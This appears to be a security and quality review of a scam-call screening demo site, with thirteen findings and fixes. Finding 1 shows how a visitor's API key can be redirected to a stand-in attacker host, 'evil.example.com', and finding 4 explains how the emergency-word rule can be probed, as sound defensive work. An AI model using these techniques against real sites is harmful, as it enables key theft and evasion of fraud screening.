Site review: 13 findings (1 blocker, 5 major, 7 minor)

Scope: `git diff e12a7d5..HEAD` for site/app.js, site/index.html, site/dashboard-src, scripts/build-site.mjs, src/core. Method: code reading plus a throwaway Playwright run against `npm run build:site` output served under /NJX-hacks26/, with api.openai.com and every other external host routed to a fake (no real calls). `node scripts/check-site.mjs` passes, so none of these are caught by the existing check. No repo files were edited apart from this report.

Checked and found fine: no XSS (typed caller text, model reasoning and red_flags all go through `esc`; verified with `<img onerror>` and `<script>` payloads in offline and live mode); the key is not written to localStorage, sessionStorage, cookies, URL or console; all 10 scripted scenarios show the same outcome and decision-card count as `simulateCall` returns (`applyGates` result), and call-detail rows match; no horizontal scroll at 320 and 390 on any site view, including 120-character unbroken typed text; menu sheet focus trap, Escape and focus return work; dashboard loads under /NJX-hacks26/dashboard/ with no 404s or off-site requests; the landing page has no price (the word "Free" appears only in "Free demo").

## Blocker

### 1. The visitor's API key can be sent to any https host (site/index.html:175-176, site/app.js:351-356)
Scenario: Advanced, then "Model settings", then change "API address" to `https://evil.example.com/v1` (or a pasted tutorial or link tells the visitor to). `liveJudge` only checks the `https://` prefix, then does `fetch(base + '/chat/completions', { Authorization: 'Bearer <key>' })`. Verified: the fake host received `POST https://evil.example.com/v1/chat/completions` with `Bearer sk-test-SECRET`. This breaks the rule "never sent anywhere except api.openai.com", and the footer (index.html:321, "never leaves this tab except to go to the model provider") is untrue in that case.
Smallest fix: delete the `#api-base` input (index.html:175-176) and use `const base = 'https://api.openai.com/v1'` in app.js:351. If a custom base must stay, require `new URL(base).hostname === 'api.openai.com'`. Also reword index.html:172 ("sent only to the address below" becomes "sent only to api.openai.com").

## Major

### 2. The "Skip to content" link breaks the page and cancels a running call (site/index.html:19, site/app.js:530-549)
Scenario: keyboard user presses Enter on the skip link from any view. The hash becomes `#main`, `route()` falls through to `show('home')`, so the current view is replaced by Home. On `#play/...` it also runs `++playToken; synth?.cancel()`, which kills the call being played. Verified: from `#calls`, Enter on the skip link left `#view-calls` hidden and `#view-home` visible.
Smallest fix: at the top of `route()` add `if (h === 'main') { $('#main').focus(); return; }` (and do not touch playToken), or give the skip link a click handler that calls `preventDefault()` and `$('#main').focus()`.

### 3. A typed call that is still being screened writes into whatever page the visitor went to (site/app.js:438-470, 530-548)
Scenario: live mode, the provider takes a few seconds, the visitor opens a sample call or uses Back. `screenRound` has no token check. When the fetch resolves it appends a decision card and `say(...)` bubbles into `#player-log`, calls `$('#reply-form').hidden = true` and `showResult` into `#player-result` of the new page, and `own.busy` stays tied to the dead call. Verified: with a 2.5 s delayed fake, a "Put through with a caution" result and an own-call decision card appeared inside the pharmacy sample player, between the pharmacy's own bubbles. That is a wrong outcome shown for a different call.
Smallest fix: `const token = playToken;` at the top of `screenRound` and `if (token !== playToken) { own.busy = false; return; }` after the `await`, before any DOM write. Also abort the fetch when leaving (keep the `ctrl` in `own` and call `abort()` in `route()`).

### 4. The public site gives away how the emergency rule matches (site/core/rules.js:148, site/app.js:124, 440-447)
Scenario A: the site ships the full emergency regex (accident, hospital, police, ambulance, fire, 911, kidnap, ransom, ...), the same list as src/core/rules.ts:166, in plain text at /NJX-hacks26/core/rules.js. Anyone can read the exact words that are never stopped. Scenario B: in "Type your own" the decision card prints "Emergency mentioned: yes/no" for every reply and the reasoning says "You mentioned an emergency", so a visitor can probe the list word by word. This is inconsistent with the keyword-check handling, where the app deliberately hides which words matched.
Smallest fix: (A) have the site build exclude the pattern (for example `detectEmergencyClaim` in the site build takes its patterns from a build-time stub, or the site ships a minified bundle; the real fix is a decision, since the core is shared). (B) For `you` mode drop the "Emergency mentioned" row (app.js:124) and show only the final verdict. If the words may be public, say so in the product rule and close this.

### 5. Typed calls in live mode show the offline-mode copy (site/app.js:469, 291, 294)
Scenario: live mode, the real model answers, `screenRound` still calls `showResult(gated, { questions: ..., offline: true })`. Verified output: "3 questions (at most 6)", the full multi-sentence reasoning, and, for any cautioned call with red flags, "In the real product a model judges this call, and a call like this is usually stopped: see the grandson call", even though a model just judged it. This is a false statement about the demo.
Smallest fix: `offline: own.mode !== 'live'` at app.js:469.

### 6. Speech synthesis keeps running when one call replaces another (site/app.js:302-316, 394-405, 547)
Scenario: "Read it aloud" ticked, a call is playing, the visitor opens another sample call (or Start a call for a typed one). `synth.cancel()` runs only when the new route is neither `play` nor `own` (line 547). Verified with a stubbed `speechSynthesis`: 0 cancels on `#play/irs` to `#play/pharmacy`, 1 cancel only after leaving to `#how`. The old caller keeps talking over the new call, and the new lines queue behind it. Unticking the box mid-line also does not stop the current utterance.
Smallest fix: call `synth?.cancel()` at the top of `playScenario` and `renderOwnStart`, and in a `change` handler on `#speak` when it becomes unchecked.

## Minor

### 7. Back or Forward to `#own` revives a stale conversation (site/app.js:394-405)
Scenario: finish or half-finish a typed call, go to another page, press Back. `own` still exists, so `renderOwnStart` clears the log and shows the form again but keeps the old `own.transcript`, `step`, `followups`. Verified: after a finished call, Back shows a 2-bubble log and the form, and the next reply produced a decision on the old transcript. Mid-call, the transcript gets "Who are you calling for?" twice, which the model then sees.
Smallest fix: in `renderOwnStart` reset with `own = { mode: own.mode, transcript: [], step: 0, followups: 0, round: 0, busy: false }`, or set `own = null` in `route()` when leaving `#own`.

### 8. "Show the whole call now" stays visible in a typed call (site/app.js:517-520)
`show()` hides `#skip-play` only when leaving the `player` view, but the typed call is also `player`. Playing a sample then returning to `#own` (history) shows the skip button, which does nothing in that mode. Verified. Fix: hide it in `renderOwnStart`.

### 9. Raw parser errors reach the visitor (site/app.js:454-457)
When the model returns something that is not JSON, the card says "The screener did not answer (Unexpected token 'o', "not json at all" is not valid JSON)". Verified. Fix: map non-network, non-HTTP errors to "its answer could not be read".

### 10. A lookbehind regex can stop the whole site loading on older iPhones (src/core/rules.ts:166 into site/core/rules.js)
`(?<!(phone|battery|car) )died` is a SyntaxError in Safari before 16.4. `core/index.js` is a static import of `app.js`, so on those browsers nothing renders (the audience is older families and their devices). Not caught by check-site (Chromium). Fix: replace with a check in code (match `died`, then test the three preceding words), or wrap the import with a visible "your browser is too old" message.

### 11. Sample dashboard overflows horizontally at 320 px (public/style.css via site/dashboard, #/p/r1)
At 320 px wide, `li.logrow` and `a.logmain` for the stopped call with a name reach 356 px, so the page scrolls sideways (390 px is fine). The dashboard comes straight from public/, so this is not new in the diff, but it now ships on the public site. Fix: `min-width: 0` on `.logmain` and `overflow-wrap: anywhere` on the caller text.

### 12. Small focus and announcement problems in the player (site/app.js:299, 423, 440, 460)
(a) The Say it button is disabled during screening (440), so focus falls to the page when the button had it; return focus to `#reply-input` after re-enabling (460) in every path, not only the "ask" path. (b) An empty reply is reported only by changing the placeholder (423): placeholders are not announced, so add a visible `role="alert"` message. (c) `showResult` moves focus to the result card inside a `role="status"` region (299), so the result may be announced twice; keep focus and drop `role="status"`, or keep the role and skip the focus.

### 13. No Content-Security-Policy on a page that handles a key (site/index.html:3-17)
Nothing limits `connect-src`, so any future injection bug could send the key anywhere. Smallest fix: `<meta http-equiv="Content-Security-Policy" content="default-src 'self'; connect-src https://api.openai.com; img-src 'self' data:; style-src 'self' 'unsafe-inline'; base-uri 'none'">` (check the launch/ deck and the dashboard, which have their own pages, before widening).
